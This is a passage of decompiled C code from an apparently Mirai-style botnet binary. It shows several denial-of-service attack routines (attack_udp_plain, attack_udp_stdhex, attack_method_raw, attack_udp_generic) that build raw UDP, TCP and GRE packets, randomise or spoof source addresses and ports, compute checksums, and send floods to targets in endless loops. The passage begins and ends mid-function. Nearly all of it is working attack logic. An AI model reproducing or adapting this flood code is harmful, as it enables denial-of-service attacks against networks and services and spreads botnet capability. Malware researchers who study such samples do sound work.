          pbVar23 = *(byte **)((int)pvVar11 + local_2c[0] * 4);
          *pbVar23 = *pbVar23 & 0x4f | 0x40;
          *pbVar23 = *pbVar23 & 0xf5 | 5;
          pbVar23[1] = bVar1;
          pbVar23[8] = bVar2;
          pbVar23[2] = 0;
          pbVar23[3] = 0x3c;
          uVar21 = (ushort)bVar2;
          if (cVar3 != '\0') {
            uVar21 = 0x40;
          }
          pbVar23[9] = 6;
          if (cVar3 != '\0') {
            *(ushort *)(pbVar23 + 6) = uVar21;
          }
          *(int *)(pbVar23 + 0xc) = iVar17;
          uVar22 = *(undefined4 *)(local_2c[0] * 0x18 + param_2 + 0x10);
          *(ushort *)(pbVar23 + 4) = (ushort)(byte)(uVar12 >> 8) | (ushort)((uVar12 & 0xff) << 8);
          *(undefined4 *)(pbVar23 + 0x10) = uVar22;
          *(ushort *)(pbVar23 + 0x14) =
               (ushort)(((uVar13 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar13 >> 8);
          pbVar23[0x20] = pbVar23[0x20] & 0xaf | 0xa0;
          pbVar23[0x21] = pbVar23[0x21] & 0xdf | (bVar4 & 1) << 5;
          *(uint *)(pbVar23 + 0x18) =
               (uint)(iVar15 << 0x18) >> 0x10 | (uint)(iVar15 << 0x10) >> 0x18;
          pbVar23[0x21] = pbVar23[0x21] & 0xef | (bVar5 & 1) << 4;
          *(ushort *)(pbVar23 + 0x16) =
               (ushort)(((uVar14 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar14 >> 8);
          pbVar23[0x21] = pbVar23[0x21] & 0xf7 | (bVar6 & 1) << 3;
          pbVar23[0x21] = pbVar23[0x21] & 0xfb | (bVar7 & 1) << 2;
          pbVar23[0x21] = pbVar23[0x21] & 0xfd | (bVar8 & 1) << 1;
          pbVar23[0x21] = bVar9 & 1 | pbVar23[0x21] & 0xfe;
          pbVar23[0x28] = 2;
          pbVar23[0x29] = 4;
          uVar20 = rand_next();
          iVar18 = ((uVar20 & 0xf) + 0x578) * 0x10000;
          *(ushort *)(pbVar23 + 0x2a) =
               (ushort)((uint)iVar18 >> 8) | (ushort)(byte)((uint)iVar18 >> 0x18);
          pbVar23[0x2c] = 4;
          pbVar23[0x2e] = 8;
          pbVar23[0x2f] = 10;
          pbVar23[0x2d] = 2;
          uVar22 = rand_next();
          pbVar23[0x3b] = 6;
          *(undefined4 *)(pbVar23 + 0x30) = uVar22;
          pbVar23[0x34] = 0;
          pbVar23[0x35] = 0;
          pbVar23[0x36] = 0;
          pbVar23[0x37] = 0;
          pbVar23[0x38] = 1;
          pbVar23[0x3a] = 3;
          pbVar23[0x39] = 3;
          local_2c[0] = local_2c[0] + 1;
        } while (local_2c[0] < (int)param_1);
      }
      do {
        do {
        } while (param_1 == 0);
        do {
          local_2c[0] = 0;
          do {
            iVar18 = local_2c[0] * 0x18 + param_2;
            pvVar19 = *(void **)((int)pvVar11 + local_2c[0] * 4);
            if (*(byte *)(iVar18 + 0x14) < 0x20) {
              uVar24 = *(uint *)(iVar18 + 0x10);
              uVar20 = rand_next();
              uVar20 = (uVar24 >> 0x18 | (uVar24 & 0xff0000) >> 8 | (uVar24 & 0xff00) << 8 |
                       uVar24 << 0x18) + (uVar20 >> *(sbyte *)(local_2c[0] * 0x18 + param_2 + 0x14))
              ;
              *(uint *)((int)pvVar19 + 0x10) =
                   uVar20 >> 0x18 | (uVar20 & 0xff0000) >> 8 | (uVar20 & 0xff00) << 8 |
                   uVar20 * 0x1000000;
            }
            if (iVar17 == -1) {
              uVar22 = rand_next();
              *(undefined4 *)((int)pvVar19 + 0xc) = uVar22;
            }
            if ((uVar12 & 0xffff) == 0xffff) {
              uVar10 = rand_next();
              *(undefined2 *)((int)pvVar19 + 4) = uVar10;
            }
            if ((uVar13 & 0xffff) == 0xffff) {
              uVar10 = rand_next();
              *(undefined2 *)((int)pvVar19 + 0x14) = uVar10;
            }
            if ((uVar14 & 0xffff) == 0xffff) {
              uVar10 = rand_next();
              *(undefined2 *)((int)pvVar19 + 0x16) = uVar10;
            }
            if (iVar15 == 0xffff) {
              uVar22 = rand_next();
              *(undefined4 *)((int)pvVar19 + 0x18) = uVar22;
            }
            if (iVar16 == 0xffff) {
              uVar22 = rand_next();
              *(undefined4 *)((int)pvVar19 + 0x1c) = uVar22;
            }
            if (bVar4 != 0) {
              uVar10 = rand_next();
              *(undefined2 *)((int)pvVar19 + 0x26) = uVar10;
            }
            *(undefined2 *)((int)pvVar19 + 10) = 0;
            uVar10 = checksum_generic(pvVar19,0x14);
            *(undefined2 *)((int)pvVar19 + 10) = uVar10;
            *(undefined2 *)((int)pvVar19 + 0x24) = 0;
            uVar10 = checksum_tcpudp(pvVar19,(int)pvVar19 + 0x14,0x2800,0x28);
            *(undefined2 *)((int)pvVar19 + 0x24) = uVar10;
            __addr = (sockaddr *)(local_2c[0] * 0x18 + param_2);
            *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)pvVar19 + 0x16);
            sendto(__fd,pvVar19,0x3c,0x4000,__addr,0x10);
            local_2c[0] = local_2c[0] + 1;
          } while (local_2c[0] < (int)param_1);
        } while (param_1 != 0);
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_udp_plain @ 0000d3b8 ----

void attack_udp_plain(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  char cVar1;
  ushort uVar2;
  void *pvVar3;
  void *pvVar4;
  uint uVar5;
  uint uVar6;
  uint uVar7;
  uint uVar8;
  uint uVar9;
  undefined4 uVar10;
  void *pvVar11;
  int iVar12;
  int extraout_r1;
  sockaddr *__addr;
  size_t sVar13;
  int iVar14;
  int *piVar15;
  ushort local_48;
  int local_3c;
  sockaddr local_38;
  
  pvVar3 = calloc(param_1,4);
  pvVar4 = calloc(param_1,4);
  uVar2 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar5 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar6 = attack_get_opt_int(param_3,param_4,0,0x200);
  uVar7 = attack_get_opt_int(param_3,param_4,0x1a,1);
  uVar7 = uVar7 & 0xffff;
  uVar8 = attack_get_opt_int(param_3,param_4,0x1b,1);
  cVar1 = attack_get_opt_int(param_3,param_4,1,1);
  local_38.sa_family = 0;
  local_38.sa_data[0] = '\0';
  local_38.sa_data[1] = '\0';
  local_38.sa_data[2] = '\0';
  local_38.sa_data[3] = '\0';
  local_38.sa_data[4] = '\0';
  local_38.sa_data[5] = '\0';
  local_38.sa_data[6] = '\0';
  local_38.sa_data[7] = '\0';
  local_38.sa_data[8] = '\0';
  local_38.sa_data[9] = '\0';
  local_38.sa_data[10] = '\0';
  local_38.sa_data[0xb] = '\0';
  local_38.sa_data[0xc] = '\0';
  local_38.sa_data[0xd] = '\0';
  uVar9 = attack_get_opt_int(param_3,param_4,0x1d,0);
  uVar9 = uVar9 & 0xff;
  if ((uVar5 & 0xffff) == 0xffff) {
    uVar5 = rand_next();
    iVar14 = (int)((ulonglong)uVar5 * (ulonglong)DAT_0000d7a8 >> 0x20);
    iVar14 = (uVar5 + (iVar14 + (uVar5 - iVar14 >> 1) >> 0xf) * -0xd8ef + 10000) * 0x10000;
    local_48 = (ushort)((uint)iVar14 >> 8) | (ushort)(byte)((uint)iVar14 >> 0x18);
  }
  else {
    local_48 = (ushort)(byte)(uVar5 >> 8) | (ushort)((uVar5 & 0xff) << 8);
  }
  if (uVar7 != 1 || (uVar8 & 0xffff) != 1) {
    uVar10 = rand_next();
    __aeabi_uidivmod(uVar10,(uVar8 & 0xffff) - uVar7);
    uVar6 = uVar7 + extraout_r1;
  }
  uVar6 = uVar6 & 0xffff;
  if (param_1 != 0) {
    sVar13 = 0;
    local_3c = 0;
    iVar14 = 0;
    do {
      pvVar11 = calloc(0xffff,1);
      *(void **)(local_3c + (int)pvVar3) = pvVar11;
      if (uVar2 == 0xffff) {
        uVar7 = rand_next();
        iVar12 = (int)((ulonglong)uVar7 * (ulonglong)DAT_0000d7a8 >> 0x20);
        *(short *)(param_2 + iVar14 + 2) =
             (short)uVar7 + (short)(iVar12 + (uVar7 - iVar12 >> 1) >> 0xf) * 0x2711 + 10000;
      }
      else {
        *(ushort *)(param_2 + iVar14 + 2) = uVar2 >> 8 | uVar2 << 8;
      }
      __addr = (sockaddr *)(param_2 + iVar14);
      iVar12 = socket(2,2,0x11);
      sVar13 = sVar13 + 1;
      iVar14 = iVar14 + 0x18;
      *(int *)(local_3c + (int)pvVar4) = iVar12;
      if (iVar12 == -1) {
        return;
      }
      local_38.sa_data[2] = '\0';
      local_38.sa_data[3] = '\0';
      local_38.sa_data[4] = '\0';
      local_38.sa_data[5] = '\0';
      local_38.sa_data._0_2_ = local_48;
      local_38.sa_family = 2;
      bind(iVar12,&local_38,0x10);
      if ((byte)__addr[1].sa_data[2] < 0x20) {
        uVar5._0_2_ = __addr[1].sa_family;
        uVar5._2_1_ = __addr[1].sa_data[0];
        uVar5._3_1_ = __addr[1].sa_data[1];
        uVar7 = rand_next();
        uVar7 = (uVar5 >> 0x18 | (uVar5 & 0xff0000) >> 8 | (uVar5 & 0xff00) << 8 | uVar5 << 0x18) +
                (uVar7 >> __addr[1].sa_data[2]);
        *(uint *)(__addr->sa_data + 2) =
             uVar7 >> 0x18 | (uVar7 & 0xff0000) >> 8 | (uVar7 & 0xff00) << 8 | uVar7 * 0x1000000;
      }
      connect(*(int *)(local_3c + (int)pvVar4),__addr,0x10);
      local_3c = local_3c + 4;
    } while (sVar13 != param_1);
  }
  do {
    for (iVar14 = 0; iVar14 < (int)param_1; iVar14 = iVar14 + 1) {
      pvVar11 = *(void **)((int)pvVar3 + iVar14 * 4);
      if (cVar1 != '\0') {
        rand_str(pvVar11,uVar6);
      }
      if (uVar9 == 0) {
        send(*(int *)((int)pvVar4 + iVar14 * 4),pvVar11,uVar6,0x4000);
      }
      else {
        piVar15 = (int *)((int)pvVar4 + iVar14 * 4);
        uVar7 = 0;
        do {
          send(*piVar15,pvVar11,uVar6,0x4000);
          if (uVar7 + 1 == uVar9) break;
          uVar7 = uVar7 + 2;
          send(*piVar15,pvVar11,uVar6,0x4000);
        } while (uVar7 != uVar9);
      }
    }
  } while( true );
}

// ---- attack_udp_stdhex @ 0000d7ac ----

void attack_udp_stdhex(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  undefined4 uVar1;
  undefined4 uVar2;
  undefined4 uVar3;
  ushort uVar4;
  undefined2 uVar5;
  undefined4 *puVar6;
  void *pvVar7;
  void *pvVar8;
  uint uVar9;
  uint uVar10;
  int __fd;
  uint extraout_r2;
  uint uVar11;
  size_t sVar12;
  sockaddr *__addr;
  int iVar13;
  int iVar14;
  bool bVar15;
  ushort local_64;
  undefined4 local_5c [4];
  undefined4 local_4c;
  undefined4 local_48;
  undefined4 local_44;
  undefined4 local_40;
  undefined4 local_3c;
  sockaddr local_38;
  
  puVar6 = (undefined4 *)calloc(param_1,4);
  pvVar7 = calloc(param_1,4);
  pvVar8 = malloc(0x400);
  memset(pvVar8,0,0x400);
  uVar4 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar9 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar10 = attack_get_opt_int(param_3,param_4,0,0x5b4);
  attack_get_opt_int(param_3,param_4,1,1);
  bVar15 = (uVar9 & 0xffff) != 0xffff;
  uVar11 = extraout_r2;
  if (bVar15) {
    uVar11 = uVar9 & 0xff;
  }
  local_38.sa_data[10] = '\0';
  local_38.sa_data[0xb] = '\0';
  local_38.sa_data[0xc] = '\0';
  local_38.sa_data[0xd] = '\0';
  local_38.sa_family = 0;
  local_38.sa_data[0] = '\0';
  local_38.sa_data[1] = '\0';
  local_38.sa_data[2] = '\0';
  local_38.sa_data[3] = '\0';
  local_38.sa_data[4] = '\0';
  local_38.sa_data[5] = '\0';
  local_38.sa_data[6] = '\0';
  local_38.sa_data[7] = '\0';
  local_38.sa_data[8] = '\0';
  local_38.sa_data[9] = '\0';
  if (bVar15) {
    local_64 = (ushort)(byte)(uVar9 >> 8) | (ushort)(uVar11 << 8);
  }
  else {
    local_64 = rand_next();
  }
  if (param_1 == 0) {
    sVar12 = 0;
  }
  else {
    sVar12 = 0;
    iVar14 = 0;
    iVar13 = 0;
    do {
      pvVar8 = calloc(0xffff,1);
      *(void **)(iVar14 + (int)puVar6) = pvVar8;
      if (uVar4 == 0xffff) {
        uVar5 = rand_next();
        *(undefined2 *)(param_2 + iVar13 + 2) = uVar5;
      }
      else {
        *(ushort *)(param_2 + iVar13 + 2) = uVar4 >> 8 | uVar4 << 8;
      }
      __addr = (sockaddr *)(param_2 + iVar13);
      __fd = socket(2,2,0);
      sVar12 = sVar12 + 1;
      iVar13 = iVar13 + 0x18;
      *(int *)(iVar14 + (int)pvVar7) = __fd;
      if (__fd == -1) {
        return;
      }
      local_38.sa_data[2] = '\0';
      local_38.sa_data[3] = '\0';
      local_38.sa_data[4] = '\0';
      local_38.sa_data[5] = '\0';
      local_38.sa_data._0_2_ = local_64;
      local_38.sa_family = 2;
      bind(__fd,&local_38,0x10);
      if ((byte)__addr[1].sa_data[2] < 0x20) {
        uVar9._0_2_ = __addr[1].sa_family;
        uVar9._2_1_ = __addr[1].sa_data[0];
        uVar9._3_1_ = __addr[1].sa_data[1];
        uVar11 = rand_next();
        uVar11 = (uVar9 >> 0x18 | (uVar9 & 0xff0000) >> 8 | (uVar9 & 0xff00) << 8 | uVar9 << 0x18) +
                 (uVar11 >> __addr[1].sa_data[2]);
        *(uint *)(__addr->sa_data + 2) =
             uVar11 >> 0x18 | (uVar11 & 0xff0000) >> 8 | (uVar11 & 0xff00) << 8 | uVar11 * 0x1000000
        ;
      }
      connect(*(int *)(iVar14 + (int)pvVar7),__addr,0x10);
      iVar14 = iVar14 + 4;
    } while (sVar12 != param_1);
  }
  uVar3 = DAT_0000dab4;
  uVar2 = DAT_0000dab0;
  uVar1 = DAT_0000daac;
  local_3c = puVar6[sVar12];
  uVar11 = 0;
  do {
    while( true ) {
      while( true ) {
        local_5c[0] = DAT_0000dab8;
        local_5c[1] = DAT_0000dabc;
        local_5c[2] = DAT_0000dac0;
        local_5c[3] = DAT_0000dac4;
        local_4c = DAT_0000dac8;
        local_48 = uVar1;
        local_44 = uVar2;
        local_40 = uVar3;
        if (0x31 < uVar11) break;
        uVar11 = uVar11 + 1;
      }
      uVar11 = rand();
      pvVar8 = (void *)local_5c[(uint)((ulonglong)uVar11 * (ulonglong)DAT_0000dacc >> 0x21) * -9 +
                                uVar11];
      if (param_1 != 0) break;
      local_3c = *puVar6;
      uVar11 = 1;
    }
    sVar12 = 0;
    do {
      iVar13 = sVar12 * 4;
      sVar12 = sVar12 + 1;
      send(*(int *)((int)pvVar7 + iVar13),pvVar8,uVar10 & 0xffff,0x4000);
    } while (sVar12 != param_1);
    local_3c = puVar6[sVar12];
    uVar11 = 1;
  } while( true );
}

// ---- attack_method_raw @ 0000dad0 ----

void attack_method_raw(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  uint uVar1;
  byte bVar2;
  byte bVar3;
  char cVar4;
  char cVar5;
  char cVar6;
  undefined2 uVar7;
  short sVar8;
  void *pvVar9;
  uint uVar10;
  uint uVar11;
  uint uVar12;
  int iVar13;
  int iVar14;
  uint uVar15;
  int __fd;
  int iVar16;
  void *pvVar17;
  int iVar18;
  ushort uVar19;
  undefined4 uVar20;
  byte *pbVar21;
  uint uVar22;
  sockaddr *__addr;
  bool bVar23;
  int local_88;
  int local_2c [2];
  
  pvVar9 = calloc(param_1,4);
  bVar2 = attack_get_opt_int(param_3,param_4,2,0);
  uVar10 = attack_get_opt_int(param_3,param_4,3,0xffff);
  bVar3 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar4 = attack_get_opt_int(param_3,param_4,5,1);
  uVar11 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar12 = attack_get_opt_int(param_3,param_4,7,0xffff);
  iVar13 = attack_get_opt_int(param_3,param_4,0,0x200);
  cVar5 = attack_get_opt_int(param_3,param_4,1,1);
  cVar6 = attack_get_opt_int(param_3,param_4,0x13,0);
  iVar14 = attack_get_opt_int(param_3,param_4,0x19,*DAT_0000e160);
  uVar15 = attack_get_opt_int(param_3,param_4,0x1d,0);
  uVar15 = uVar15 & 0xff;
  __fd = socket(2,3,0xff);
  if (__fd != -1) {
    local_2c[0] = 1;
    iVar16 = setsockopt(__fd,0,3,local_2c,4);
    if (iVar16 != -1) {
      uVar1 = uVar10 & 0xffff;
      local_2c[0] = 0;
      if (param_1 != 0) {
        iVar16 = iVar13 * 0x10000;
        do {
          iVar18 = local_2c[0];
          pvVar17 = calloc(0x5e6,4);
          *(void **)((int)pvVar9 + iVar18 * 4) = pvVar17;
          pbVar21 = *(byte **)((int)pvVar9 + local_2c[0] * 4);
          *pbVar21 = *pbVar21 & 0x4f | 0x40;
          *pbVar21 = *pbVar21 & 0xf5 | 5;
          pbVar21[1] = bVar2;
          pbVar21[8] = bVar3;
          bVar23 = cVar4 != '\0';
          *(ushort *)(pbVar21 + 4) = (ushort)((uVar1 << 0x18) >> 0x10) | (ushort)(byte)(uVar10 >> 8)
          ;
          pbVar21[9] = 0x2f;
          if (bVar23) {
            pbVar21[6] = 0x40;
            pbVar21[7] = 0;
          }
          *(ushort *)(pbVar21 + 2) =
               (ushort)((uint)((iVar16 + 0x340000) * 0x100) >> 0x10) |
               (ushort)(byte)((uint)(iVar16 + 0x340000) >> 0x18);
          pbVar21[0x16] = 8;
          pbVar21[0x17] = 0;
          *(int *)(pbVar21 + 0xc) = iVar14;
          uVar20 = *(undefined4 *)(local_2c[0] * 0x18 + param_2 + 0x10);
          pbVar21[0x18] = pbVar21[0x18] & 0x4f | 0x40;
          pbVar21[0x18] = pbVar21[0x18] & 0xf5 | 5;
          *(undefined4 *)(pbVar21 + 0x10) = uVar20;
          pbVar21[0x19] = bVar2;
          *(ushort *)(pbVar21 + 0x1c) =
               (ushort)((~uVar1 << 0x18) >> 0x10) | (ushort)(byte)(~uVar1 >> 8);
          uVar19 = (ushort)bVar2;
          if (bVar23) {
            uVar19 = 0x40;
          }
          *(ushort *)(pbVar21 + 0x1a) =
               (ushort)((uint)((iVar16 + 0x1c0000) * 0x100) >> 0x10) |
               (ushort)(byte)((uint)(iVar16 + 0x1c0000) >> 0x18);
          pbVar21[0x20] = bVar3;
          if (bVar23) {
            *(ushort *)(pbVar21 + 0x1e) = uVar19;
          }
          pbVar21[0x21] = 0x11;
          iVar18 = rand_next();
          if (cVar6 == '\0') {
            *(uint *)(pbVar21 + 0x28) = ~(iVar18 - 0x400U);
          }
          else {
            *(undefined4 *)(pbVar21 + 0x28) = *(undefined4 *)(pbVar21 + 0x10);
          }
          *(int *)(pbVar21 + 0x24) = iVar18;
          local_2c[0] = local_2c[0] + 1;
          *(ushort *)(pbVar21 + 0x30) =
               (ushort)((uint)((iVar16 + 0x80000) * 0x100) >> 0x10) |
               (ushort)(byte)((uint)(iVar16 + 0x80000) >> 0x18);
          *(ushort *)(pbVar21 + 0x2c) =
               (ushort)(((uVar11 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar11 >> 8);
          *(ushort *)(pbVar21 + 0x2e) =
               (ushort)(((uVar12 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar12 >> 8);
        } while (local_2c[0] < (int)param_1);
      }
      do {
        do {
          local_88 = iVar13 + 8;
          local_2c[0] = 0;
        } while (param_1 == 0);
        do {
          iVar16 = local_2c[0] * 0x18 + param_2;
          pvVar17 = *(void **)((int)pvVar9 + local_2c[0] * 4);
          if (*(byte *)(iVar16 + 0x14) < 0x20) {
            uVar22 = *(uint *)(iVar16 + 0x10);
            uVar10 = rand_next();
            uVar10 = (uVar22 >> 0x18 | (uVar22 & 0xff0000) >> 8 | (uVar22 & 0xff00) << 8 |
                     uVar22 << 0x18) + (uVar10 >> *(sbyte *)(local_2c[0] * 0x18 + param_2 + 0x14));
            *(uint *)((int)pvVar17 + 0x10) =
                 uVar10 >> 0x18 | (uVar10 & 0xff0000) >> 8 | (uVar10 & 0xff00) << 8 |
                 uVar10 * 0x1000000;
          }
          if (iVar14 == -1) {
            uVar20 = rand_next();
            *(undefined4 *)((int)pvVar17 + 0xc) = uVar20;
          }
          if (uVar1 == 0xffff) {
            sVar8 = rand_next();
            *(short *)((int)pvVar17 + 4) = sVar8;
            *(ushort *)((int)pvVar17 + 0x1c) = ~(sVar8 - 1000U);
          }
          if ((uVar11 & 0xffff) == 0xffff) {
            uVar7 = rand_next();
            *(undefined2 *)((int)pvVar17 + 0x2c) = uVar7;
          }
          if ((uVar12 & 0xffff) == 0xffff) {
            uVar7 = rand_next();
            *(undefined2 *)((int)pvVar17 + 0x2e) = uVar7;
          }
          uVar10 = 0xffff;
          if (cVar6 == '\0') {
            uVar20 = rand_next();
            *(undefined4 *)((int)pvVar17 + 0x28) = uVar20;
          }
          else {
            *(undefined4 *)((int)pvVar17 + 0x28) = *(undefined4 *)((int)pvVar17 + 0x10);
          }
          if (cVar5 != '\0') {
            rand_str((int)pvVar17 + 0x34,iVar13);
          }
          *(undefined2 *)((int)pvVar17 + 10) = 0;
          uVar7 = checksum_generic(pvVar17,0x14);
          *(undefined2 *)((int)pvVar17 + 10) = uVar7;
          *(undefined2 *)((int)pvVar17 + 0x22) = 0;
          uVar7 = checksum_generic((int)pvVar17 + 0x18,0x14);
          *(undefined2 *)((int)pvVar17 + 0x22) = uVar7;
          *(undefined2 *)((int)pvVar17 + 0x32) = 0;
          uVar7 = checksum_tcpudp((int)pvVar17 + 0x18,(int)pvVar17 + 0x2c,
                                  *(undefined2 *)((int)pvVar17 + 0x30),local_88);
          __addr = (sockaddr *)(local_2c[0] * 0x18 + param_2);
          *(undefined4 *)(__addr->sa_data + 2) = *(undefined4 *)((int)pvVar17 + 0x10);
          *(undefined2 *)((int)pvVar17 + 0x32) = uVar7;
          if (uVar15 != 0) {
            uVar10 = 0;
          }
          *(undefined2 *)(local_2c[0] * 0x18 + param_2) = 2;
          __addr->sa_data[0] = '\0';
          __addr->sa_data[1] = '\0';
          if (uVar15 != 0) {
            do {
              sendto(__fd,pvVar17,iVar13 + 0x34U,0x4000,(sockaddr *)(local_2c[0] * 0x18 + param_2),
                     0x10);
              uVar10 = uVar10 + 1;
            } while (uVar10 != uVar15);
          }
          else {
            sendto(__fd,pvVar17,iVar13 + 0x34U,0x4000,__addr,0x10);
          }
          local_2c[0] = local_2c[0] + 1;
        } while (local_2c[0] < (int)param_1);
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_udp_generic @ 0000e164 ----
void attack_udp_generic(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  byte bVar1;
  byte bVar2;
  char cVar3;
  char cVar4;
  undefined2 uVar5;
  void *pvVar6;
  uint uVar7;
  uint uVar8;
  uint uVar9;
  int iVar10;
  uint uVar11;
  uint uVar12;
  int iVar13;
  uint uVar14;
  int iVar15;
  void *pvVar16;
  byte *pbVar17;
  int extraout_r1;
  uint extraout_r3;
  undefined4 uVar18;
  sockaddr *__addr;
  int local_7c;
  uint local_48;
  int local_2c [2];
  
  pvVar6 = calloc(param_1,4);
  bVar1 = attack_get_opt_int(param_3,param_4,2,0);
  uVar7 = attack_get_opt_int(param_3,param_4,3,0xffff);
  bVar2 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,0);
  uVar8 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar9 = attack_get_opt_int(param_3,param_4,7,0xffff);
  iVar10 = attack_get_opt_int(param_3,param_4,0,0x200);
  uVar11 = attack_get_opt_int(param_3,param_4,0x1a,1);
  uVar11 = uVar11 & 0xffff;
  uVar12 = attack_get_opt_int(param_3,param_4,0x1b,1);
  uVar12 = uVar12 & 0xffff;
  cVar4 = attack_get_opt_int(param_3,param_4,1,1);
  iVar13 = attack_get_opt_int(param_3,param_4,0x19,*DAT_0000e738);
  uVar14 = attack_get_opt_int(param_3,param_4,0x1d,0);
  local_48 = extraout_r3;
  if (uVar11 == 1 && uVar12 == 1) {
    local_48 = iVar10 << 0x10;
  }
  if (uVar11 == 1 && uVar12 == 1) {
    local_48 = local_48 >> 0x10;
  }
  else {
    uVar18 = rand_next();
    __aeabi_uidivmod(uVar18,uVar12 - uVar11);
    local_48 = uVar11 + extraout_r1 & 0xffff;
  }
  iVar10 = socket(2,3,0x11);
  if (iVar10 != -1) {
    local_2c[0] = 1;
    iVar15 = setsockopt(iVar10,0,3,local_2c,4);
    if (iVar15 != -1) {
      local_2c[0] = 0;
      if (param_1 != 0) {
        do {
          iVar15 = local_2c[0];
          pvVar16 = calloc(0x5e6,1);
          *(void **)((int)pvVar6 + iVar15 * 4) = pvVar16;
          pbVar17 = *(byte **)((int)pvVar6 + local_2c[0] * 4);
          *pbVar17 = *pbVar17 & 0x4f | 0x40;
          *pbVar17 = *pbVar17 & 0xf5 | 5;
          iVar15 = local_2c[0] + 1;
          pbVar17[1] = bVar1;
          pbVar17[8] = bVar2;
          if (cVar3 != '\0') {
            pbVar17[6] = 0x40;
            pbVar17[7] = 0;
          }
          pbVar17[9] = 0x11;
          *(ushort *)(pbVar17 + 2) =
               (ushort)((local_48 + 0x1c) * 0x1000000 >> 0x10) |
               (ushort)(byte)((local_48 + 0x1c) * 0x10000 >> 0x18);
          *(int *)(pbVar17 + 0xc) = iVar13;
          uVar18 = *(undefined4 *)(local_2c[0] * 0x18 + param_2 + 0x10);
          *(ushort *)(pbVar17 + 4) =
               (ushort)(((uVar7 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar7 >> 8);
          *(undefined4 *)(pbVar17 + 0x10) = uVar18;
          *(ushort *)(pbVar17 + 0x14) =
               (ushort)(((uVar8 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar8 >> 8);
          *(ushort *)(pbVar17 + 0x18) =
               (ushort)((local_48 + 8) * 0x1000000 >> 0x10) |
               (ushort)(byte)((local_48 + 8) * 0x10000 >> 0x18);
          *(ushort *)(pbVar17 + 0x16) =
               (ushort)(((uVar9 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar9 >> 8);
          local_2c[0] = iVar15;
        } while (iVar15 < (int)param_1);
      }
      do {
        do {
        } while (param_1 == 0);
        do {
          local_2c[0] = 0;
          do {
            iVar15 = local_2c[0] * 0x18 + param_2;
            pvVar16 = *(void **)((int)pvVar6 + local_2c[0] * 4);
            if (*(byte *)(iVar15 + 0x14) < 0x20) {
              uVar12 = *(uint *)(iVar15 + 0x10);
              uVar11 = rand_next();
              uVar11 = (uVar12 >> 0x18 | (uVar12 & 0xff0000) >> 8 | (uVar12 & 0xff00) << 8 |
                       uVar12 << 0x18) + (uVar11 >> *(sbyte *)(local_2c[0] * 0x18 + param_2 + 0x14))
              ;
              *(uint *)((int)pvVar16 + 0x10) =
                   uVar11 >> 0x18 | (uVar11 & 0xff0000) >> 8 | (uVar11 & 0xff00) << 8 |
                   uVar11 * 0x1000000;
            }
            if (iVar13 == -1) {
              uVar18 = rand_next();
              *(undefined4 *)((int)pvVar16 + 0xc) = uVar18;
            }
            if ((uVar7 & 0xffff) == 0xffff) {
              uVar5 = rand_next();
              *(undefined2 *)((int)pvVar16 + 4) = uVar5;
            }
            if ((uVar8 & 0xffff) == 0xffff) {
              uVar5 = rand_next();
              *(undefined2 *)((int)pvVar16 + 0x14) = uVar5;
            }
            if ((uVar9 & 0xffff) == 0xffff) {
              uVar5 = rand_next();
              *(undefined2 *)((int)pvVar16 + 0x16) = uVar5;
            }
            if (cVar4 != '\0') {
              rand_str((int)pvVar16 + 0x1c,local_48);
            }
            local_7c = local_48 + 8;
            *(undefined2 *)((int)pvVar16 + 10) = 0;
            uVar5 = checksum_generic(pvVar16,0x14);
            *(undefined2 *)((int)pvVar16 + 10) = uVar5;
            *(undefined2 *)((int)pvVar16 + 0x1a) = 0;
            uVar5 = checksum_tcpudp(pvVar16,(int)pvVar16 + 0x14,*(undefined2 *)((int)pvVar16 + 0x18)
                                    ,local_7c);
            *(undefined2 *)((int)pvVar16 + 0x1a) = uVar5;
            __addr = (sockaddr *)(local_2c[0] * 0x18 + param_2);
            *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)pvVar16 + 0x16);
            if ((uVar14 & 0xff) == 0) {
              sendto(iVar10,pvVar16,local_48 + 0x1c,0x4000,__addr,0x10);
            }
            else {
              uVar11 = 0;
              do {
                sendto(iVar10,pvVar16,local_48 + 0x1c,0x4000,
                       (sockaddr *)(local_2c[0] * 0x18 + param_2),0x10);
                uVar11 = uVar11 + 1;
              } while (uVar11 != (uVar14 & 0xff));
            }
            local_2c[0] = local_2c[0] + 1;
          } while (local_2c[0] < (int)param_1);
        } while (param_1 != 0);
      } while( true );
    }
    close(iVar10);
  }
  return;
}

// ---- attack_udp_custom @ 0000e73c ----

void attack_udp_custom(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  char cVar1;
  ushort uVar2;
  void *pvVar3;
  void *pvVar4;
  uint uVar5;
  uint uVar6;
  uint uVar7;
  uint uVar8;
  void *__buf;
  uint uVar9;
  void *pvVar10;
  undefined4 uVar11;
  int iVar12;
  int extraout_r1;
  sockaddr *__addr;
  size_t sVar13;
  int iVar14;
  ushort local_44;
  int local_3c;
  sockaddr local_38;
  
  pvVar3 = calloc(param_1,4);
  pvVar4 = calloc(param_1,4);
  uVar2 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar5 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar6 = attack_get_opt_int(param_3,param_4,0,0x200);
  uVar7 = attack_get_opt_int(param_3,param_4,0x1a,1);
